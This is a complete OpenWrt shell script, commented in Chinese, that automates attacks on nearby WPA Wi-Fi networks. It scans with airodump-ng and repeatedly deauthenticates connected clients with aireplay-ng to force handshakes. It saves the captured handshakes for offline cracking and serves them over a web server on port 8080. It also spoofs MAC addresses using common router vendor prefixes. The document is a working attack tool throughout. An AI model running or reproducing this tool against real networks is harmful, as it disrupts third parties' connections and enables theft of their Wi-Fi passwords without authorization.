#!/bin/sh
# ============================================================
# aircrackNG_v2609.sh —— OpenWrt 抓包+破解脚本(airodump-ng 抓握手包 + aircrack-ng 破解)
# 8488 适配版 (192.168.99.1 XTR8488, SNAPSHOT r36271, mt7915e/mt798x, aarch64)
# 基于 zt_v6.sh 扩展, 2026-09 重命名并统一版本号(v2609)
#
# 相对原版(2023)的关键改动:
#   1) shebang 改为 /bin/sh —— 这台机器只有 busybox ash, 没有 bash;
#      用 sh -n 校验过语法({{ }}/let/&> 本 ash 均支持)。
#   2) 监听接口改用 iw 手工创建原始 monitor 接口(hcxmon<n>), 不再用
#      uci 写 wireless + wifi reload 创建 —— 现代 OpenWrt/mac80211 不给
#      monitor 接口赋 uci macaddr, 旧方案"按随机MAC在 ifconfig 里找接口"
#      必落空(踩坑总结 Bug4)。这里改按 phy 索引直接定位接口。
#   3) 只占用【空闲】射频: 自动检测 idle radio(无已启用接口、无运行时网卡),
#      在 idle 的那个 phy 上建 hcxmon; 绝不触碰在用的 radio0(5G AP) 与
#      radio1(2.4G STA)。本机 idle 的是 radio2(5G, disabled)。
#   4) 移除所有会破坏现有WiFi的动作: 不删 default_radio、不改 country、
#      不 DisabledWifi/EnabledWifi 在用的射频、不写 /etc/config/wireless。
#   5) 退出只删本次建的 hcxmon<n>, 系统零残留。
# ============================================================

# 颜色
red='\e[91m'; green='\e[92m'; yellow='\e[1;33m'; magenta='\e[95m'; cyan='\e[96m'; none='\e[0m'

Error()   { read -sp "$(echo -e "\n${red}$*${none}\n")"; }
Notifi()  { read -sp "$(echo -e "\n${green}$*${none}\n")"; }
PrintTrueInfo()  { echo -e "\n${yellow}$*${none}\n"; }
PrintFalseInfo() { echo -e "\n${red}$*${none}\n"; }

ram_info=

# 生成随机热点名+MAC 前缀列表
MacAddress() {
	[ ! -e /etc/config/scp ] && mkdir -p /etc/config/scp
	cat > /etc/config/scp/ap_mac.txt <<-'EOF'
	TP-LINK^BC:46:99
	CMCC^18:69:DA
	CMCC^50:5D:AC
	CMCC^98:00:6A
	CMCC^D0:59:95
	CMCC^9C:FE:A1
	TP-LINK^B8:F8:83
	TP-LINK^BC:46:99
	CMCC^88:D2:74
	CMCC^0C:6A:BC
	CMCC^8C:60:AD
	HONOR^34:71:46
	HUAWEI^14:77:40
	MERCURY^BC:54:FC
	TP-LINK^48:0E:EC
	TP-LINK^78:44:FD
	TP-LINK^80:EA:07
	TP-LINK^80:8F:1D
	MERCURY^C0:A5:DD
	Xiaomi^28:D1:27
	CMCC^24:CA:CB
	HUAWEI^10:E9:53
	TP-LINK^24:69:68
	TP-LINK^64:6E:97
	TP-LINK^50:BD:5F
	TP-LINK^60:3A:7C
	TP-LINK^F8:8C:21
	Tenda^C8:3A:35
	TP-LINK^BE:A6:15
	Xiaomi^28:6C:07
	TP-LINK^54:75:95
	TP-LINK^DC:FE:18
	MERCURY^1C:60:DE
	Xiaomi^9C:9D:7E
	HUAWEI^54:F2:94
	TP-LINK^B8:F8:83
	MERCURY^50:3A:A0
	Tenda^C8:3A:35
	TP-LINK^74:05:A5
	MERCURY^C0:61:18
	EOF
}

# 生成随机 MAC (iw 建原始终端接口只需要一个合法随机 MAC, 不设 ssid;
# 品牌前缀仅作显示用, 不影响抓包)
GetMacName() {
	[ ! -e /etc/config/scp/ap_mac.txt ] && PrintFalseInfo "没有找到存放ap mac地址的文档" && exit
	get_mac_num=$(wc -l < /etc/config/scp/ap_mac.txt)
	num=0
	while :; do
		[ "${num}" = "100" ] && exit
		num=$((num+1))
		get_name_mac=$(sed -n "$(awk -v lineNum="$get_mac_num" 'BEGIN{srand();print int(rand() * 1000000 % lineNum + 1)}')p" /etc/config/scp/ap_mac.txt)
		[ -z "${get_name_mac}" ] && continue
		host_name=$(echo "${get_name_mac}" | cut -d '^' -f 1)
		wlan_mac="$(echo "${get_name_mac}" | cut -d '^' -f 2)$(hexdump -n 3 -e '/1 ":%02x"' /dev/urandom)"
		[ -n "${host_name}" ] && [ -n "${wlan_mac}" ] && [ "$(echo "${wlan_mac}" | wc -L)" = "17" ] && break
	done
}

# [核心] 检测空闲射频: 该 radio 下没有任何"已启用"接口, 且运行时没有它的网卡
# 收集所有空闲 radio 索引到 IDLE_LIST(空格分隔, 如 "0 2"); 全忙则空
# 同时收集每个空闲射频的频段/htmode/信道到并行列表 IDLE_BAND_LIST/IDLE_HTMODE_LIST/IDLE_CHAN_LIST
detect_idle_radio() {
	local r sec d busy idx band htmode chan
	IDLE_LIST=; IDLE_BAND_LIST=; IDLE_HTMODE_LIST=; IDLE_CHAN_LIST=
	for r in $(uci show wireless | grep '=wifi-device' | sed 's/wireless\.//; s/=.*//'); do
		idx=${r#radio}; busy=0
		for sec in $(uci show wireless | grep '=wifi-iface' | sed 's/wireless\.//; s/=.*//'); do
			[ "$(uci get wireless.${sec}.device 2>/dev/null)" = "${r}" ] || continue
			[ "$(uci get wireless.${sec}.disabled 2>/dev/null)" = "1" ] && continue
			busy=1; break
		done
		if [ "${busy}" = "0" ]; then
			for d in $(ls /sys/class/net 2>/dev/null); do
				case "${d}" in
					phy${idx}-*) busy=1; break ;;
					hcxmon*)     busy=1; break ;;
				esac
			done
		fi
		if [ "${busy}" = "0" ]; then
			# 收集所有空闲射频索引及详细信息
			IDLE_LIST="${IDLE_LIST} ${idx}"
			band="$(uci get wireless.${r}.band 2>/dev/null)"
			htmode="$(uci get wireless.${r}.htmode 2>/dev/null)"
			chan="$(uci get wireless.${r}.channel 2>/dev/null)"
			[ -z "${band}" ]   && band="?"
			[ -z "${htmode}" ] && htmode="?"
			[ -z "${chan}" ]   && chan="?"
			IDLE_BAND_LIST="${IDLE_BAND_LIST} ${band}"
			IDLE_HTMODE_LIST="${IDLE_HTMODE_LIST} ${htmode}"
			IDLE_CHAN_LIST="${IDLE_CHAN_LIST} ${chan}"
		fi
	done
	IDLE_LIST="${IDLE_LIST# }"; IDLE_BAND_LIST="${IDLE_BAND_LIST# }"
	IDLE_HTMODE_LIST="${IDLE_HTMODE_LIST# }"; IDLE_CHAN_LIST="${IDLE_CHAN_LIST# }"
	[ -n "${IDLE_LIST}" ] && return 0
	IDLE_IDX=
	return 1
}

# 从空闲射频列表中选择一个: 只有一个直接用; 多个则手动选择
# 菜单显示每个射频的频段/htmode/信道, 便于区分
choose_idle_radio() {
	local n idx band htmode chan
	if [ -z "${IDLE_LIST}" ]; then
		IDLE_IDX=
		return 1
	fi
	# 只有一个空闲射频, 直接使用
	if [ -z "$(echo ${IDLE_LIST} | tr ' ' '\n' | sed '/^$/d' | wc -l | tr -d ' ')" ] || \
	   [ "$(echo ${IDLE_LIST} | tr ' ' '\n' | sed '/^$/d' | wc -l | tr -d ' ')" = "1" ]; then
		IDLE_IDX="${IDLE_LIST}"
		return 0
	fi
	# 多个空闲射频, 手动选择
	while :; do
		clear
		echo -e "\n${yellow}============================================${none}"
		echo -e "${yellow}  检测到多个空闲射频, 请选择要用于抓包的射频${none}"
		echo -e "${yellow}============================================${none}"
		echo -e "${cyan}  序号  射频      频段      模式      信道${none}"
		echo -e "${cyan}  -----------------------------------------${none}"
		n=0
		for idx in ${IDLE_LIST}; do
			n=$((n+1))
			band="$(echo ${IDLE_BAND_LIST} | tr ' ' '\n' | sed '/^$/d' | sed -n "${n}p")"
			htmode="$(echo ${IDLE_HTMODE_LIST} | tr ' ' '\n' | sed '/^$/d' | sed -n "${n}p")"
			chan="$(echo ${IDLE_CHAN_LIST} | tr ' ' '\n' | sed '/^$/d' | sed -n "${n}p")"
			# 频段显示为 2.4G / 5G
			case "${band}" in
				2g) band="2.4G" ;;
				5g) band="5G"   ;;
			esac
			echo -e "${green}  ${n}${none}        radio${idx}    ${band}      ${htmode}     ${chan}"
		done
		echo -e "${cyan}  -----------------------------------------${none}"
		echo -en "\033[?25h${magenta}请选择序列号【1-${n}】【按q退出】：${none}"; read sel_radio || { PrintFalseInfo "终端输入不可用(非交互运行)，退出"; exit; }
		[ -z "${sel_radio}" ] && Error "输入为空，回车后重新输入" && continue
		[ "${sel_radio}" = "q" ] && exit
		[ -n "$(echo ${sel_radio} | egrep '[a-zA-Z]')" ] && Error "输入的内容没有定义功能，请按照提示输入" && continue
		[ "${sel_radio}" -lt "1" ] || [ "${sel_radio}" -gt "${n}" ] && Error "输入的数值超出范围，请按照提示输入" && continue
		# 取第 sel_radio 个空闲射频索引
		IDLE_IDX="$(echo ${IDLE_LIST} | tr ' ' '\n' | sed '/^$/d' | sed -n "${sel_radio}p")"
		[ -n "${IDLE_IDX}" ] && return 0
		Error "选择无效，请重新输入"
	done
}

# 用 iw 在空闲射频 idx 上创建原始监听接口 hcxmon<idx>, 返回接口名
# 不写 /etc/config/wireless、不 wifi reload —— 现有 WiFi 零打扰
setup_raw_monitor() {
	local idx="$1"
	local iface="hcxmon${idx}"
	# 先清掉该 phy 上残留的同名接口
	if [ -d /sys/class/net/${iface} ]; then
		iw dev ${iface} del >/dev/null 2>&1
	fi
	GetMacName
	monitor_mac="${wlan_mac}"
	if iw phy${idx} interface add ${iface} type monitor addr ${wlan_mac} >/dev/null 2>&1 \
	   && ip link set ${iface} up >/dev/null 2>&1 \
	   && [ -d /sys/class/net/${iface} ]; then
		Monitor_driver="${iface}"
		echo -e "\n${yellow}监听接口创建完成: ${iface}  MAC:${wlan_mac}  热点名:${host_name}${none}\n"
		return 0
	fi
	iw dev ${iface} del >/dev/null 2>&1
	PrintFalseInfo "创建监听接口 ${iface}(phy${idx}) 失败"
	return 1
}

# 删除本次创建的监听接口 (iw 方式, 系统零残留)
DeleteMonitor() {
	if [ -n "${Monitor_driver}" ] && [ -d /sys/class/net/${Monitor_driver} ]; then
		iw dev ${Monitor_driver} del >/dev/null 2>&1
	fi
	# 兜底: 清理所有 hcxmon*
	for d in $(ls /sys/class/net 2>/dev/null); do
		case "${d}" in hcxmon*) iw dev "${d}" del >/dev/null 2>&1 ;; esac
	done
}

# 检测/清理历史残留的监听接口(用 iw 方式, 不改 uci)
CheckMonitor() {
	local changed=0 d
	for d in $(ls /sys/class/net 2>/dev/null); do
		case "${d}" in
			hcxmon*|phy*-mon*)
				iw dev "${d}" del >/dev/null 2>&1 && changed=1 ;;
		esac
	done
	[ "${changed}" = "1" ] || PrintTrueInfo "监听接口清理完成"
}

# 关闭/启用网卡无线功能 —— 8488 适配版为保护在用的 radio0/radio1 一律空操作
DisabledWifi() { :; }
EnabledWifi()  { :; }

# 获取 wifi 相关信息(airodump-ng 扫描)
Get_Wifi_Info() {
	PrintTrueInfo "正在扫描无线网络，请等待30秒......"
	[ -f ./output*.csv ] && rm output*.csv
	[ -f /tmp/output*.csv ] && rm /tmp/output*.csv
	[ -e /tmp/zb.txt ] && rm /tmp/zb.txt
	[ -e /tmp/_zb.txt ] && rm /tmp/_zb.txt
	[ -e /tmp/output-01.csv ] && rm -f /tmp/output-01.csv

	# 由 chosen phy 的已启用信道生成 airodump 的 -c 参数(剔除 (disabled) 信道)
	idx=${Monitor_driver#hcxmon}
	chanlist=$(iw phy${idx} info | grep -v '(disabled)' | sed -n 's/^\s*\* [0-9][0-9]*\.[0-9]* MHz \[\([0-9][0-9]*\)\].*$/\1/p' | tr '\n' ',' | sed 's/,$//')
	[ -z "${chanlist}" ] && chanlist="1-13"

	# 扫描前确保无残留抓包进程(防止上一轮没杀干净导致双开 = watchdog重启元凶)
	killall -9 airodump-ng 2>/dev/null
	sleep 1

	# 直接后台运行(不用 {..}& 包子shell), $! 即 airodump-ng 本体 PID
	airodump-ng -c "${chanlist}" ${Monitor_driver} -w /tmp/output -o csv >/dev/null 2>&1 &
	SCAN_PID=$!
	sleep 30
	# 先 TERM 优雅停, 确认死了; 没死立刻 -9, 再 killall 兜底, 绝不留残留
	kill -TERM ${SCAN_PID} 2>/dev/null; sleep 2
	kill -0 ${SCAN_PID} 2>/dev/null && kill -9 ${SCAN_PID} 2>/dev/null
	killall -9 airodump-ng 2>/dev/null
	sleep 1

	awk -F, '/WPA/{print $1}' /tmp/output-01.csv > /tmp/BSSID.txt
	awk -F, '/WPA/{print $4}' /tmp/output-01.csv > /tmp/Channel.txt
	awk -F, '/WPA/{print $9}' /tmp/output-01.csv > /tmp/Power.txt
	awk -F, '/WPA/{print $10}' /tmp/output-01.csv > /tmp/beacons.txt
	awk -F, '/WPA/{print $11}' /tmp/output-01.csv > /tmp/date.txt
	awk -F, '/WPA/{print $14}' /tmp/output-01.csv > /tmp/ESSID.txt
	sed -i "s/^\ //g;s/^$/uknow/g;s/ /\^\&/g" /tmp/ESSID.txt
	sed -i "s/ //g" /tmp/date.txt /tmp/beacons.txt /tmp/Channel.txt /tmp/Power.txt
	cat /tmp/output-01.csv | grep -v 'WPA' > /tmp/Station.txt
	num=1
	while :; do
		BSSID="$(sed -n "${num}p" /tmp/BSSID.txt)"
		Channel="$(sed -n "${num}p" /tmp/Channel.txt)"
		Power="$(sed -n ${num}p /tmp/Power.txt)"
		beacons="$(sed -n ${num}p /tmp/beacons.txt)"
		date="$(sed -n ${num}p /tmp/date.txt)"
		ESSID="$(sed -n ${num}p /tmp/ESSID.txt)"
		[ -z ${BSSID} ] && break
		if [ ! -z "$(cat /tmp/Station.txt | grep ${BSSID})" ]; then
			Station_tmp=$(awk -F, '/'${BSSID}'/{print $1}' /tmp/Station.txt | sed -n '1p')
			echo -e "\t${Power}\t${BSSID}  ${Channel}\t${beacons}\t${date}\t${ESSID}\t\t${Station_tmp}" >> /tmp/_zb.txt
		else
			echo -e "\t${Power}\t${BSSID}  ${Channel}\t${beacons}\t${date}\t${ESSID}" >> /tmp/_zb.txt
		fi
		num=$((num+1))
	done
	sort -n -k 2 -t - /tmp/_zb.txt | awk '{print NR "" $0}' > /tmp/zb.txt
	wifi_num=$(cat /tmp/BSSID.txt | wc -l)
}

# 菜单
Menu() {
	while :; do
		[ ! -e /tmp/zb.txt ] && PrintFalseInfo "没有找到zb.txt文档" && return 1
		CleanKill; clear
		echo -e "${yellow}No.\tPower\tBSSID\t\tChannel\tBeacons\tDate\tESSID\t\tStation${none}"
		cat /tmp/zb.txt | sed 's/\^\&//g'; echo ""
		echo -en "\033[?25h${magenta}请选择要抓包WiFi的序列号【1-${wifi_num}】，重新扫描【s】，退出【q】，列出抓到的握手包【t】\n自动抓包【a】，请按提示输入：${none}"; read select_num || { PrintFalseInfo "终端输入不可用(非交互运行)，退出"; exit; }
		[ -z "${select_num}" ] && Error "输入为空，回车后重新输入" && continue
		if [ "${select_num}" = "s" ]; then
			Get_Wifi_Info; continue
		elif [ "${select_num}" = "t" ]; then
			Get_Cap; continue
		elif [ "${select_num}" = "a" ]; then
			[ -f /tmp/RamInfo ] && rm /tmp/RamInfo
			Auto_Capture_Package; continue
		elif [ "${select_num}" = "q" ]; then
			DeleteMonitor; EnabledWifi; CleanKill; exit
		elif [ -n "$(echo ${select_num} | egrep '[a-zA-Z]')" ]; then
			Error "输入的内容没有定义功能，请按照提示输入"; continue
		elif [ "${select_num}" -gt "${wifi_num}" ] || [ "${select_num}" -lt "0" ]; then
			Error "输入的数值超出范围，请按照提示输入"; continue
		fi
		package_name="zb.txt"; Get_Info ${select_num}; [ $? != 0 ] && continue || break
	done
}

# 获取 WiFi 信息
Get_Info() {
	Bsid="$(sed -n "$*p" /tmp/${package_name} | awk '{print $3}')"
	Chanel="$(sed -n "$*p" /tmp/${package_name} | awk '{print $4}')"
	Esid="$(sed -n $*p /tmp/${package_name} | awk '{print $7}')"
	Station="$(sed -n $*p /tmp/${package_name} | awk '{print $8}')"
	[ -z ${Bsid} ] && Error "没有提取到WiFi的mac地址，重新选择一下吧" && return 1
	PrintTrueInfo "已选择【${Esid}】"; sleep 1; return 0
}

# 自动抓包
Auto_Capture_Package() {
	[ ! -f /tmp/zb.txt ] && Error "没有找到存放抓包文档" && return 1
	awk '{ if($8 != ""){print $0}}' /tmp/zb.txt | sort -nur >/tmp/auto_zb.txt
	[[ ! -f /tmp/auto_zb.txt || -z "$(cat /tmp/auto_zb.txt)" ]] && Error "没有获取到带有客户端的WiFi" && return 1
	wifi_line_num=$(wc -l < /tmp/auto_zb.txt)
	[ -f /tmp/handshake_packt.txt ] && rm -f /tmp/handshake_packt.txt
	line_num=0
	while [ "${line_num}" -lt "${wifi_line_num}" ]; do
		line_num=$((line_num+1))
		clear; package_name="auto_zb.txt"; Get_Info ${line_num}; [ $? != 0 ] && continue
		[ -f /tmp/cap/"${Esid}".cap ] && PrintTrueInfo "${Esid} 已经抓到握手包" && sleep 2 && continue
		AccuseWifi; [ $? = 2 ] && break
	done
	[ -f /tmp/handshake_packt.txt ] && { CleanKill; clear; echo -e "${yellow}以下是抓到的握手包，点击链接就可以导出来\n\n${green}$(cat /tmp/handshake_packt.txt)${none}"; echo; read -sp "导完回车返回菜单"; }
}

# 检测抓到的握手包
CheckHandshake() {
	num_while=1
	while :; do
		if [ -f /tmp/cap/tmp_1-01.cap ]; then
			{ aircrack-ng /tmp/cap/tmp_1-01.cap > /tmp/packe_if.log; } &
			AIR_PID=$!; sleep 4
			[ ! -z ${AIR_PID} ] && kill -9 ${AIR_PID} >/dev/null 2>&1
			[[ -f /tmp/packe_if.log && "$(grep -a 'Killed packets' /tmp/packe_if.log 2>/dev/null)" != "" ]] && num_while=$((num_while+1))
			if [ "${num_while}" = "20" ]; then
				killall -2 airodump-ng >/dev/null 2>&1; rm -rf /tmp/cap/tmp_1-01*
				GrabPack&
				air_pid=$!
				[ ! -z ${air_pid} ] && kill -2 ${air_pid}
				num_while=1
			fi
		fi
	done
}

# 抓包
GrabPack() {
	airodump-ng --bssid ${Bsid} -w /tmp/cap/tmp_1 -c ${Chanel} ${Monitor_driver} &
	ZPID=$!
}

# 清理抓包产生临时文件和终止程序
CleanKill() {
	[ ! -z ${ZPID} ] && kill -TERM ${ZPID} >/dev/null 2>&1
	[ ! -z ${CPID} ] && kill -TERM ${CPID} >/dev/null 2>&1
	[ ! -z ${CHSK} ] && kill -TERM ${CHSK} >/dev/null 2>&1
	[ ! -z ${air_pid} ] && kill -TERM ${air_pid} >/dev/null 2>&1
	killall -9 airodump-ng >/dev/null 2>&1; killall -9 aircrack-ng >/dev/null 2>&1; killall -9 aireplay-ng >/dev/null 2>&1
	rm -rf /tmp/cap/tmp_1-01*
}

# 清理内存
CleanMem() {
	echo 1 > /proc/sys/vm/drop_caches; echo 2 > /proc/sys/vm/drop_caches; echo 3 > /proc/sys/vm/drop_caches
}

# 退出抓包并显示退出信息
Exit_Info() { CleanKill; CleanMem; rm /tmp/Noclient >/dev/null 2>&1; clear; PrintTrueInfo "$*正在退出抓包. . ."; }

# 攻击 wifi 网络
AccuseWifi() {
	[ ! -e /tmp/cap ] && mkdir -p /tmp/cap
	[ ! -L /cap/cap ] && ln -s /tmp/cap /cap
	[ -f /tmp/packe_if.log ] && rm -rf /tmp/packe_if.log
	echo 1 /proc/sys/vm/drop_caches >/dev/null 2>&1; PrintTrueInfo "可按任意键退出抓包程序"
	sleep 2; GrabPack&
	air_pid=$!
	if [ -n "$(echo "${Esid}" | sed 's/[-,0-9,a-z,A-Z,_,@]//g')" ] || [ -n "$(echo ${Esid} | egrep '\<uknow\>')" ]; then
		Esid="$(echo ${Bsid} | sed 's/:/-/g')"
	fi
	Crack&
	CPID=$!
	CheckHandshake&
	CHSK=$!
	count_a=0; count_b=0; start_time=1
	while :; do
		if [ -f /tmp/packe_if.log ] && [ -n "$(grep -a '1 handshake' /tmp/packe_if.log 2>/dev/null)" ]; then
			[ -e /tmp/cap/tmp_1-01.cap ] && mv /tmp/cap/tmp_1-01.cap /tmp/cap/"${Esid}".cap
			CleanKill; clear
			if [ ${select_num} != a ]; then
				echo -e "\n\n${yellow}* * *已经抓到${Esid}握手包* * *${none}\n" && test -e /tmp/running.txt && rm /tmp/running.txt
				echo -e "\n${yellow}抓到的握手包在这个网址中，请单击下面的网址导出握手包\n\nhttp://${ip_address}:8080${none}/cap/${Esid}.cap\n"
				echo ""; read -sp "$(echo -e "${green}回车后继续抓包${none}")"
			else
				echo -e "\n\n${yellow}* * *已经抓到${Esid}握手包* * *${none}\n"; sleep 2; echo "http://${ip_address}:8080/cap/${Esid}.cap\n" >> /tmp/handshake_packt.txt
			fi
			CleanMem; break
		fi
		[[ ${select_num} == a && -f /tmp/packe_if.log ]] && packt_num="$(awk '/Read /{print $2}' /tmp/packe_if.log 2>/dev/null | sed -n 1p)"
		[ -n "$(grep 'No networks found' /tmp/packe_if.log 2>/dev/null)" ] && count_a=$((count_a+1))
		if [ ${count_a} = 12 ]; then
			Exit_Info "没有检测到WiFi网络，稍后重新扫描网络看看，"; sleep 1; [[ ${select_num} != a ]] && Notifi "回车后返回菜单"
			return
		fi
		read -t 1 -n 1 selct_q
		if [ "$?" = "0" ]; then
			[ "${selct_q}" = "d" ] && rm -rf /tmp/cap/*
			PrintTrueInfo "正在退出抓包. . ."; CleanKill; CleanMem
			[ "${selct_q}" = "q" ] && return 2 || return 1
		fi
		if [[ ${select_num} == a && -f /tmp/packe_if.log ]]; then
			[ "$(awk '/Read /{print $2}' /tmp/packe_if.log 2>/dev/null | sed -n 1p)" = "${packt_num}" ] && count_b=$((count_b+1)) || count_b=0
			start_time=$((start_time+1))
			if [ "$(cat /tmp/RamInfo 2>/dev/null)" = 1 ]; then
				read -n 1 selct_q; [ "${selct_q}" = "d" ] && rm -rf /tmp/cap/*
				[ -f /tmp/RamInfo ] && rm /tmp/RamInfo
				break
			fi
			[[ ${start_time} == 180 ]] && { Exit_Info; break; }
			[[ ${count_b} == 40 ]] && { Exit_Info "这个WiFi抓包没有希望了，"; sleep 1; break; }
			[[ "$(cat /tmp/Noclient 2>/dev/null)" == 1 ]] && { Exit_Info "没有检测到客户端，"; sleep 1; break; }
		fi
	done
}

# 掉线攻击
Crack() {
	client_mac=; count=0
	while :; do
		[[ $count == 35 && "${select_num}" == a ]] && echo 1 > /tmp/Noclient
		[[ -z "${Bsid}" || -z "${Esid}" || -z "${Monitor_driver}" ]] && Error "没有获取到WiFi的名称|mac地址|驱动名称，无法攻击重新选择一下WiFi" && return 1
		if [ -e /tmp/cap/tmp_1-01.csv ]; then
			count=$((count+1))
			client_mac="$(cat /tmp/cap/tmp_1-01.csv | grep ${Bsid} | grep -v CCMP | cut -d ',' -f 1)"
			[[ -z "${client_mac}" ]] && { sleep 1; continue; }
		else
			sleep 1; continue
		fi
		sleep 1
		for i in ${client_mac}; do
			if [ -f /tmp/cap/tmp_1-01.cap ]; then
				[[ -f /tmp/packe_if.log && -n "$(grep -a '1 handshake' /tmp/packe_if.log 2>/dev/null)" ]] && sleep 2 && return 0
				aireplay-ng -0 ${ac_num} -a ${Bsid} -c ${i} ${Monitor_driver} --ignore-negative-one >/dev/null 2>&1
				killall aireplay-ng >/dev/null 2>&1; sleep 20
			else
				break
			fi
			sleep 1
		done
		CleanMem; sleep 1
	done
}

# 显示信息
PrintRamSmall() {
	clear; PrintFalseInfo "检测内存不足，请把握手包导出来，避免路由器死机丢失抓到的握手包"
	echo -e "${yellow}抓到的握手包在下面的网址中，请单击下面的网址导出抓到的握手包,\
\n  握手包导出来后， 输入【d】后脚本会清理抓到的握手包
	\n\n\thttp://${ip_address}:8080${none}/cap${none}"
}

# 监控内存大小
MonitorRam() {
	while :; do
		ram_free="$(awk '/MemFree/{print $2}' /proc/meminfo)"
		ram_free=$((ram_free/1024))
		[ ${ram_free} -le 10 ] && { clear; echo 1 > /tmp/RamInfo; CleanKill; CleanMem; PrintRamSmall; }
	done
}

# nginx 配置
NginxConfig() {
	if [ ! -f /etc/nginx/conf.d/autoindex.conf ] || [ -z "$(grep 8080 /etc/nginx/conf.d/autoindex.conf >/dev/null 2>&1)" ]; then
		[ ! -e /etc/nginx/conf.d ] && mkdir -p /etc/nginx/conf.d
		[ ! -e /cap ] && mkdir /cap
		cat > /etc/nginx/conf.d/autoindex.conf <<-'EOF'
		server {
		    listen 8080;
		    server_name  localhost;
		    root /cap;
		    autoindex on;
		}
		EOF
		/etc/init.d/nginx restart
	fi
}

# uhttpd 配置
UhttpdConfig() {
	if [ -z "$(grep "uhttpd 'cap'" /etc/config/uhttpd)" ]; then
		[ ! -e /cap ] && mkdir /cap
		echo "
config uhttpd 'cap'
list listen_http		0.0.0.0:8080
option home			 '/cap'" >> /etc/config/uhttpd
		/etc/init.d/uhttpd restart
	fi
}

# 挂载 NFS 设置
MountNfs() {
	client_ip=$(export | grep 'SSH_CLIENT' | cut -d "'" -f 2 | awk '{print $1}')
	[ -z ${client_ip} ] && PrintFalseInfo "没有检测到客户端登录的IP地址" && exit
	[ "$(mount -l | grep ${client_ip})" != "" ] && return 0
	while :; do
		clear
		echo ""; echo -en "${magenta}请输入挂载的盘符和对应的目录，如：【a/seek】【按q退出】：${none}"; read disk_path
		[[ "${disk_path}" == "q" ]] && exit
		[ -z "${disk_path}" ] && Error "输入为空，请重新输入" && continue
		mount -t nfs ${client_ip}:/${disk_path} /mnt -o nolock
		[ "$?" != "0" ] && Error "磁盘没有挂载成功，请重新输入磁盘" || break
	done
}

# 检测抓包脚本依赖软件是否存在
CheckSoftware() {
	command -v aircrack-ng >/dev/null 2>&1 || { Error "系统中没有找到抓包工具aircrack-ng请先安装"; exit; }
}

# 获取抓到的握手包
Get_Cap() {
	if [ -d /tmp/cap ] && [ -n "$(ls /tmp/cap/ 2>/dev/null)" ]; then
		ls /tmp/cap > /tmp/Cap.txt
		PrintTrueInfo "以下是抓到的握手包链接，点击即可下载，使用ssh终端需要复制到浏览器中访问才能进行下载"
		while read line; do
			echo -e "http://${ip_address}:8080/cap/${line}\n"
		done < /tmp/Cap.txt
		Notifi "处理完成，回车返回主菜单" && return 0
	else
		Notifi "没有发现有抓到的握手包" && return 1
	fi
}

# 主要程序 ===============================================>
ac_num=${ac_num:-20}
CheckSoftware
CleanKill
CheckMonitor
CleanMem
# MountNfs

# 蜘蛛网服务器
if [ -e /etc/nginx ]; then
	NginxConfig
elif [ -f /etc/config/uhttpd ]; then
	UhttpdConfig
else
	PrintFalseInfo "没有找到网页服务器" && exit
fi
ip_address="$(uci get network.lan.ipaddr)"
[ ! -e /etc/config/scp/ap_mac.txt ] && MacAddress

# 自动选空闲射频: 确保只用 idle 的 phy(本机为 radio2/5G), 不碰在用的 radio0/radio1
if ! detect_idle_radio; then
	PrintFalseInfo "没有任何空闲射频, 为不影响你现有的WiFi, 脚本拒绝使用在用射频, 退出"
	exit 0
fi
# 多个空闲射频时手动选择, 只有一个则直接用
if ! choose_idle_radio; then
	PrintFalseInfo "没有选择空闲射频, 退出"
	exit 0
fi
echo -e "\n${yellow}选用空闲射频: radio${IDLE_IDX} (phy${IDLE_IDX})${none}"

if ! setup_raw_monitor "${IDLE_IDX}"; then
	PrintFalseInfo "监听接口创建失败, 退出"
	DeleteMonitor
	exit 1
fi

# 陷阱: 退出/中断时删除本次监听接口, 系统零残留
CLEANING=0
cleanup_on_exit() {
	[ "${CLEANING}" = "0" ] && { CLEANING=1; CleanKill; DeleteMonitor; CleanMem; [ -n "${ram_id}" ] && kill -TERM ${ram_id} >/dev/null 2>&1; }
}
trap "CLEANING=1; CleanKill; DeleteMonitor; CleanMem; [ -n \"\${ram_id}\" ] && kill -TERM \${ram_id} >/dev/null 2>&1; exit 130" INT TERM HUP
trap "cleanup_on_exit" EXIT

MonitorRam&
ram_id=$!
Get_Wifi_Info
while :; do
	Menu; AccuseWifi; CleanMem
done
# <==================================================
